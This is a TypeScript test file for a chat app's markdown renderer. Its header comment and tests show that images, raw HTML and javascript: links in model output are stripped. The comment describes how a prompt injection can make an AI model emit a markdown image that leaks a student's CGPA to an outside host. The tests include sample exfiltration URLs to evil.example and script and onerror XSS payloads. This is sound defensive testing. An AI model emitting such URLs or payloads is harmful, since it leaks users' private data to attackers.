// @vitest-environment node
//
// MarkdownContent renders LLM output. The default rehype-sanitize schema allows
// <img src="https://...">, so model output containing a markdown image would
// make the browser fetch that URL as soon as the message renders -- a zero-click
// exfiltration channel for anything a prompt injection can get into the URL
// (e.g. the student's CGPA in a query string). The production CSP
// (img-src 'self' data: blob:) already blocks cross-origin images, so this is a
// second layer that doesn't depend on that header. Chat answers never need images.
import { describe, expect, it } from 'vitest'
import { renderToStaticMarkup } from 'react-dom/server'
import { MarkdownContent } from '../components/ui/markdown-content'

const render = (content: string, sanitize?: boolean) =>
  renderToStaticMarkup(<MarkdownContent content={content} sanitize={sanitize} />)

describe('model output cannot make the browser fetch an arbitrary URL', () => {
  it('drops a markdown image entirely, so its URL never reaches the page', () => {
    const html = render('Your CGPA is fine. ![x](https://evil.example/p.png?d=cgpa-8.5)')
    expect(html).not.toContain('<img')
    expect(html).not.toContain('evil.example')
    expect(html).not.toContain('cgpa-8.5')
    expect(html).toContain('Your CGPA is fine.')
  })

  it('drops an image with a title and with reference-style syntax', () => {
    const html = render('![a](https://evil.example/a.png "t")\n\n![b][r]\n\n[r]: https://evil.example/b.png')
    expect(html).not.toContain('<img')
    expect(html).not.toContain('evil.example')
  })

  it('drops a data: URI image', () => {
    expect(render('![x](data:image/svg+xml;base64,PHN2Zz48L3N2Zz4=)')).not.toContain('<img')
  })

  it('treats raw HTML in the output as inert text, not elements', () => {
    const html = render('<img src="https://evil.example/x.png" onerror="alert(1)"> <script>alert(1)</script>')
    expect(html).not.toMatch(/<img[\s>]/)
    expect(html).not.toMatch(/<script[\s>]/)
    expect(html).not.toContain('onerror="')
  })

  it('strips javascript: links', () => {
    const html = render('[click me](javascript:alert(1))')
    expect(html).not.toContain('javascript:')
  })
})

describe('everything else still renders', () => {
  it('formats text, lists, tables and code', () => {
    const html = render('**bold** and `code`\n\n- one\n- two\n\n| a | b |\n|---|---|\n| 1 | 2 |')
    expect(html).toContain('<strong>bold</strong>')
    expect(html).toContain('<code>code</code>')
    expect(html).not.toContain('[object Object]') // react-markdown's `node` prop must not leak into the DOM
    expect(html).toContain('<li>one</li>')
    expect(html).toContain('<table')
    expect(html).toContain('<td>1</td>')
  })

  it('opens normal links in a new tab without leaking the opener', () => {
    const html = render('[DAU](https://www.dau.ac.in/)')
    expect(html).toContain('href="https://www.dau.ac.in/"')
    expect(html).toContain('target="_blank"')
    expect(html).toContain('rel="noopener noreferrer"')
  })
})

describe('the document viewer path is deliberately unchanged', () => {
  it('sanitize={false} (trusted corpus text) still renders images', () => {
    expect(render('![x](https://www.dau.ac.in/a.png)', false)).toContain('<img')
  })
})
